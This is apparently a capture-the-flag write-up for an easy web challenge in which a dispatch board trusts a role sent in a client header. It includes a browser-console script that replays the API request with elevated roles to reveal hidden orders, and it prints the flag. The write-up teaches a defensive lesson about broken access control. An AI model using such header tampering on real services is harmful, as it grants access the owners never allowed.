# Vinta Dispatch (Web)

**Event:** UNIT7000 CTF | **Category:** Websites | **Difficulty:** Easy | **Date solved:** 29 Nov 2026

---

### In plain English
A shipping board showed secret orders only to captains, but the web page itself told the server which role the visitor had. Claiming to be a captain was enough.

> A **flag** is the secret code word hidden in each challenge. Finding it proves the challenge was solved.

### The detailed walkthrough
The rest of this page is the step-by-step version, with the commands I used.

---

### Challenge Description

A dispatch board (Next.js) shows "today's sailings from Zamboanga port" and hints: **"Captains see the sealed orders."** I load as a non-captain and only see public sailings; the flag is in the sealed orders.

```text
https://3ed8a7aac6aa.unit7000.site/
"Today's sailings from Zamboanga port. Captains see the sealed orders."
```

---

### Reconnaissance

DevTools → Network on load:

```json
GET /api/dispatch -> { "sailings": [ {vessel, route, time} x3 ] }
```

No cookies, no Authorization header, no query params on the request. With no session to tamper with, the role gate had to live elsewhere, so I read the page bundle. The anomaly in `app.js`:

```javascript
fetch("/api/dispatch", { headers: { "x-dispatch-role": "sailor" } })
// response may include sealedOrders; UI renders it only if present
```

The client **sends its own role** in a header, hardcoded to `"sailor"`. That's attacker-controlled.

---

### Exploitation

1. Replayed the request with an elevated role via the console:
   ```javascript
   (async () => {
     for (const role of ['captain', 'admin', 'commander', 'officer']) {
       const r = await fetch('/api/dispatch', { headers: { 'x-dispatch-role': role } });
       const j = await r.json();
       console.log(role, '->', JSON.stringify(j.sealedOrders ?? j));
     }
   })();
   ```

2. `x-dispatch-role: captain` returned the `sealedOrders` field containing the flag.

| x-dispatch-role | Result |
|---|---|
| sailor (default) | sailings only, no sealed orders |
| **captain** | **sealedOrders present → flag** |

---

### Pivots & Dead Ends

- **Tried:** looking for a role cookie / JWT to flip → **Result:** `/api/dispatch` had **no cookies or auth headers at all** → **Why:** the server doesn't use a session for this → **Pivot to:** reading `app.js` to find how the role is sent.
- **Tried:** hitting `/dispatch` (as shown in the Network File column) → **Result:** would miss, since the real path is `/api/dispatch` → **Why:** the File column truncates to the last path segment → **Pivot to:** the full `/api/dispatch` path from the bundle.

---

### Solver Script

`vinta-dispatch/solve.js` (browser console)

```javascript
// Replay /api/dispatch with an elevated client-supplied role header.
(async () => {
  for (const role of ['captain', 'admin', 'commander', 'officer']) {
    const r = await fetch('/api/dispatch', { headers: { 'x-dispatch-role': role } });
    const j = await r.json();
    console.log(role, '->', JSON.stringify(j.sealedOrders ?? j));
  }
})();
```

---

### Flag

`U7{never_trust_the_client_ba8c5c57f6}`

---

### Tools Used

- Browser DevTools (Network): saw `/api/dispatch` with no auth
- Next.js page bundle (`app.js`): found the hardcoded `x-dispatch-role` header
- Browser console (fetch): replayed with `captain`

---

### Key Takeaways

- When there's no cookie/token but access is still "gated," suspect a **client-supplied header/param** the UI sends silently. Read the JS to find it.
- Replaying a request with a changed header is a one-liner in the console; no proxy needed for a quick test.
- Client-set role headers are the same anti-pattern as `isAdmin=true` in a cookie. Never trust the client.
